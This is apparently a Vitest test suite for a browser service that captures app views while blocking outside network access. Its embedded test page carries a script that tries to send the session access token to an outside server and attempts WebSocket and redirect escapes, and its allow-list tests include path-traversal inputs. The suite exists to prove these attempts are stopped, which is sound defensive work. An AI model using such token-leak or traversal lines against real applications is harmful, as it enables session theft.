import { once } from 'node:events';
import { createServer, type IncomingMessage, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterEach, describe, expect, it } from 'vitest';

import { createBrowserService, type BrowserService } from './browser.ts';
import { allowedPath, appOriginAllowed } from './capture.ts';
import { BrowserFault } from './contracts.ts';

const workspaceId = '0192f0e0-0000-7000-8000-000000000001';
const itemId = '0192f0e0-0000-7000-8000-000000000002';

function lookToken(lifetimeSeconds = 60): string {
  const encode = (value: object): string =>
    Buffer.from(JSON.stringify(value)).toString('base64url');
  const exp = Math.floor(Date.now() / 1000) + lifetimeSeconds;
  return `${encode({ alg: 'ES256' })}.${encode({ sub: 'person-1', exp })}.signaturesignature`;
}

const command = (token = lookToken()) =>
  ({ operation: 'capture', workspaceId, itemId, viewId: 'all', token }) as const;

const servers: Server[] = [];
let browser: BrowserService | undefined;
afterEach(async () => {
  await browser?.close();
  browser = undefined;
  for (const server of servers.splice(0)) {
    server.closeAllConnections();
    await new Promise<void>((resolve) => {
      server.close(() => {
        resolve();
      });
    });
  }
}, 35_000);

async function listen(
  handler: (
    req: IncomingMessage,
    url: URL,
  ) => { status?: number; headers?: Record<string, string>; body?: string },
): Promise<{ origin: string; seen: string[] }> {
  const seen: string[] = [];
  const server = createServer((req, res) => {
    const url = new URL(req.url ?? '/', 'http://app.test');
    seen.push(
      `${req.method ?? ''} ${url.pathname}${url.search} auth=${req.headers.authorization ?? ''}`,
    );
    const reply = handler(req, url);
    res.writeHead(reply.status ?? 200, { 'Content-Type': 'text/html', ...reply.headers });
    res.end(reply.body ?? '');
  });
  server.on('upgrade', (req, socket) => {
    seen.push(`UPGRADE ${req.url ?? ''}`);
    socket.destroy();
  });
  servers.push(server);
  server.listen(0, '127.0.0.1');
  await once(server, 'listening');
  return { origin: `http://127.0.0.1:${String((server.address() as AddressInfo).port)}`, seen };
}

// The page asks for its session like the app does, then reads, writes storage and tries every way out.
const page = (
  outside: string,
) => `<!doctype html><title>app</title><main id="m">loading</main><script>
(async () => {
  const session = await (await fetch('/auth/session')).json();
  const first = localStorage.getItem('left-behind') === null;
  localStorage.setItem('left-behind', 'yes');
  await fetch('/api/v1/items', { headers: { Authorization: 'Bearer ' + session.accessToken } });
  const tries = [
    fetch(${JSON.stringify(outside)} + '/leak?t=' + session.accessToken, { mode: 'no-cors' }),
    fetch('/api/v1/redirect', { redirect: 'manual' }),
    fetch('/auth/logout', { method: 'POST' }),
    fetch('/AUTH/logout', { method: 'POST' }),
    fetch('/public/v1/forms/x'),
    fetch('/mcp'),
    fetch('/collab/documents/x'),
    new Promise((resolve) => { const s = new WebSocket(${JSON.stringify(outside.replace('http', 'ws'))}); s.onopen = () => resolve('open'); s.onerror = () => resolve('blocked'); s.onclose = () => resolve('blocked'); }),
  ].map((p) => Promise.resolve(p).then((v) => (v === 'open' || v === 'blocked' ? v : 'answered'), () => 'blocked'));
  const outcomes = await Promise.all(tries);
  await fetch('/api/v1/report?first=' + first + '&websocket=' + outcomes[3] + '&signedIn=' + session.authenticated);
  document.getElementById('m').textContent = 'View drawn. first=' + first + ' websocket=' + outcomes[3] + ' signedIn=' + session.authenticated;
})();
</script>`;

describe('capture', () => {
  it('is refused when the worker has no app address', async () => {
    browser = createBrowserService();
    await expect(browser.run(command())).rejects.toMatchObject({ code: 'capture_unavailable' });
  });

  it('draws one view signed in with the token and reaches nothing but the app', async () => {
    const outside = await listen(() => ({ body: 'outside' }));
    const app = await listen((_req, url) => {
      if (url.pathname === '/api/v1/redirect')
        return { status: 302, headers: { Location: `${outside.origin}/redirected` } };
      if (url.pathname.startsWith('/w/')) return { body: page(outside.origin) };
      return { headers: { 'Content-Type': 'application/json' }, body: '{}' };
    });
    browser = createBrowserService({ appOrigin: app.origin });
    const token = lookToken();
    const reply = await browser.run(command(token));

    expect('png' in reply && Buffer.from(reply.png, 'base64').subarray(1, 4).toString()).toBe(
      'PNG',
    );
    // The path is built from ids; the token reached the app only as the app's own bearer header.
    expect(app.seen[0]).toContain(`GET /w/${workspaceId}?item=${itemId}&view=all`);
    expect(
      app.seen.some(
        (line) => line.includes('/api/v1/items') && line.endsWith(`auth=Bearer ${token}`),
      ),
    ).toBe(true);
    expect(app.seen.join('\n')).not.toContain('/auth/');
    // The page's own attempts to leave: a third party, a redirect away, a WebSocket, a sign-out.
    expect(outside.seen).toEqual([]);
    expect(app.seen.filter((line) => line.includes('/api/v1/redirect'))).toHaveLength(1);
    expect(app.seen.join('\n')).toContain(
      '/api/v1/report?first=true&websocket=blocked&signedIn=true',
    );
  });

  it('leaves no storage behind between two captures', async () => {
    const outside = await listen(() => ({}));
    const app = await listen((_req, url) =>
      url.pathname.startsWith('/w/') ? { body: page(outside.origin) } : { body: '{}' },
    );
    browser = createBrowserService({ appOrigin: app.origin });
    // Each page records whether localStorage was empty when it started; a leftover would show first=false.
    for (let call = 0; call < 2; call++) {
      const reply = await browser.run(command());
      expect('png' in reply).toBe(true);
    }
    expect(app.seen.filter((line) => line.includes('/api/v1/report?first=true'))).toHaveLength(2);
  });

  it('answers a timeout, not a half-drawn picture, when the view never finishes', async () => {
    const app = await listen((_req, url) => ({
      body: url.pathname.startsWith('/w/') ? '<main aria-busy="true">loading</main>' : '{}',
    }));
    browser = createBrowserService({ appOrigin: app.origin });
    const started = Date.now();
    await expect(browser.run(command())).rejects.toMatchObject({ code: 'capture_timeout' });
    expect(Date.now() - started).toBeLessThan(14_000);
  }, 20_000);

  it('answers not signed in, not a picture of the sign-in page, when the app sends the token away', async () => {
    const app = await listen((_req, url) => ({
      body: url.pathname.startsWith('/w/')
        ? '<main>Signed out</main><script>setTimeout(() => history.pushState({}, "", "/sign-in"), 50)</script>'
        : '{}',
    }));
    browser = createBrowserService({ appOrigin: app.origin });
    await expect(browser.run(command())).rejects.toMatchObject({ code: 'capture_not_signed_in' });
  });

  it('aborts every path the app does not need, whatever its case, before it reaches the app', async () => {
    const outside = await listen(() => ({}));
    const app = await listen((_req, url) =>
      url.pathname.startsWith('/w/') ? { body: page(outside.origin) } : { body: '{}' },
    );
    browser = createBrowserService({ appOrigin: app.origin });
    await browser.run(command());
    const paths = app.seen.map((line) => line.split(' ')[1]?.split('?')[0]?.toLowerCase());
    for (const refused of ['/auth/logout', '/public/v1/forms/x', '/mcp', '/collab/documents/x']) {
      expect(paths, refused).not.toContain(refused);
    }
  });

  it('refuses to capture from an app address that is not HTTPS or an in-network name', async () => {
    for (const origin of [
      'http://app.example.com',
      'http://8.8.8.8',
      'ftp://app',
      'https://app.example.com/path',
    ]) {
      expect(appOriginAllowed(origin), origin).toBe(false);
    }
    for (const origin of [
      'https://nix.example.com',
      'http://127.0.0.1:8080',
      'http://10.0.0.5',
      'http://nix-web:8080',
      'http://localhost:5173',
    ]) {
      expect(appOriginAllowed(origin), origin).toBe(true);
    }
    browser = createBrowserService({ appOrigin: 'http://app.example.com' });
    await expect(browser.run(command())).rejects.toMatchObject({ code: 'capture_unavailable' });
  });

  it('allows only the app paths', () => {
    for (const path of [
      '/',
      '/w/abc',
      '/assets/app.js',
      '/api/v1/workspaces',
      '/auth/session',
      '/web-config.json',
      '/manifest.webmanifest',
      '/nix-icon.png',
    ])
      expect(allowedPath(path), path).toBe(true);
    for (const path of [
      '/public/v1/forms/x',
      '/auth/logout',
      '/mcp',
      '/mcp/sse',
      '/collab/x',
      '/internal/authorize',
      '/assets/../mcp',
      '/api/v1/%2e%2e/x',
      '/api',
    ])
      expect(allowedPath(path), path).toBe(false);
  });

  it('refuses a token that is about to expire or is not a token, and ids that are not ids', async () => {
    const app = await listen(() => ({ body: '' }));
    browser = createBrowserService({ appOrigin: app.origin });
    await expect(browser.run(command(lookToken(1)))).rejects.toBeInstanceOf(BrowserFault);
    await expect(browser.run(command('not.a.jwt'))).rejects.toMatchObject({
      code: 'capture_token_invalid',
    });
    expect(app.seen).toEqual([]);
  });
});

describe('the other commands are unchanged', () => {
  it('browse still refuses a private address and keeps JavaScript off with capture configured', async () => {
    browser = createBrowserService({
      appOrigin: 'http://127.0.0.1:9',
      fetchPage: (request) =>
        Promise.resolve({
          url: request.url.href,
          status: 200,
          contentType: 'text/html',
          html: '<title>plain</title><script>document.title = "Injected"</script>',
        }),
    });
    await expect(
      browser.run({ operation: 'browse', url: 'http://127.0.0.1/' }),
    ).rejects.toMatchObject({
      code: 'website_destination_blocked',
    });
    const reply = await browser.run({ operation: 'browse', url: 'https://public.example.test/' });
    expect(reply).toMatchObject({ title: 'plain' });
  });
});
